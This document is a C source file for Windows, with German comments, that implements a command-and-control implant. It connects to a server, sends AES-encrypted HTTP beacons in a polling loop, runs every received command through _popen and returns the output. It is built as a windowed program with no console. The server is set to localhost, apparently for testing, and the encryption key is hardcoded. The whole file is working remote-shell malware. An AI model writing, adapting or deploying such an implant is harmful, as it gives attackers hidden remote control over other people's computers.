#include "crypto.h"
#include <winsock2.h>
#include <windows.h>
#include <ws2tcpip.h>
#include <stdio.h>
#include <string.h>
#include <stdint.h>

#pragma comment(lib, "ws2_32.lib")



int sleep_ms = 3000;
char key[16] = "SecretKey12345";

void encrypted_send_http(SOCKET sock, char* data, int data_len, char* key) {
    char iv[16];
    BCryptGenRandom(NULL, iv, 16, BCRYPT_USE_SYSTEM_PREFERRED_RNG);
    char encrypted[4096];
    int enc_len = sizeof(encrypted);
    aes_encrypt(data, data_len, key, iv, encrypted, &enc_len);

    int total = 16 + enc_len;
    char packet[8192];
    int header_len = snprintf(packet, sizeof(packet),
        "POST / HTTP/1.1\r\n"
        "Host: 127.0.0.1\r\n"
        "Content-Length: %d\r\n"
        "\r\n",
        total);
    memcpy(packet + header_len, iv, 16);
    memcpy(packet + header_len + 16, encrypted, enc_len);

    send(sock, packet, header_len + 16 + enc_len, 0);
}

int encrypted_recv_http(SOCKET sock, char* out, int out_size, char* key) {
    char buffer[8192];
    int received = recv(sock, buffer, sizeof(buffer), 0);
    if (received <= 0) return -1;

    buffer[received] = '\0';
    char* body = strstr(buffer, "\r\n\r\n");
    if (body == NULL) {
        printf("kein body");
        return -1;
    } 
    body += 4;
    char iv[16];
    memcpy(iv, body, 16);

    int enc_len = received - (body - buffer) - 16;
    char* encrypted = body + 16;

    int dec_len = out_size;
    aes_decrypt(encrypted, enc_len, key, iv, out, &dec_len);
    out[dec_len] = '\0';
    return dec_len;
}



void ExecuteCommand(char *cmd, char *output, int output_size) {
    FILE *pipe = _popen(cmd, "r");
    if(pipe == NULL) return;

    output[0] = '\0';
    char line[256];
    while(fgets(line, sizeof(line), pipe) != NULL) {
        strncat(output, line, output_size - strlen(output) - 1);
    }
    _pclose(pipe);
}




int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
    (void)hInstance; (void)hPrevInstance; (void)lpCmdLine; (void)nCmdShow;

    WSADATA wsa;
    SOCKET sock;
    struct sockaddr_in server;

    char buffer[4096];

    // Winsock initialisieren
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) {
        printf("WSAStartup fehlgeschlagen\n");
        return 1;
    }

    sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);

    if (sock == INVALID_SOCKET) {
        printf("Socket fehlgeschlagen\n");
        WSACleanup();
        return 1;
    }

    // Server konfigurieren
    memset(&server, 0, sizeof(server));

    server.sin_family = AF_INET;
    server.sin_port = htons(8080);
    inet_pton(AF_INET, "127.0.0.1", &server.sin_addr);

    // Verbindung herstellen
    if (connect(sock, (struct sockaddr*)&server, sizeof(server)) == SOCKET_ERROR) {
        printf("Connect fehlgeschlagen: %d\n", WSAGetLastError());
        closesocket(sock);
        WSACleanup();
        return 1;
    }

    printf("Verbunden!\n");



    char next_message[4096] = "POLL";

    while(1) {
        encrypted_send_http(sock, next_message, strlen(next_message), key);
        strcpy(next_message, "POLL");  // reset für nächste Runde

        char response[4096];
        int received = encrypted_recv_http(sock, response, sizeof(response), key);
        if (received <= 0) break;

        if (strcmp(response, "NOP") != 0) {
            if (strcmp(response, "ping") == 0) {
                strcpy(next_message, "pong");
            } else {
                ExecuteCommand(response, next_message, sizeof(next_message));
                if (strlen(next_message) == 0) {
                    strcpy(next_message, "no output");
                }
            }
        }

        Sleep(sleep_ms);
    }

    
    // Aufräumen
    closesocket(sock);
    WSACleanup();

    return 0;
}
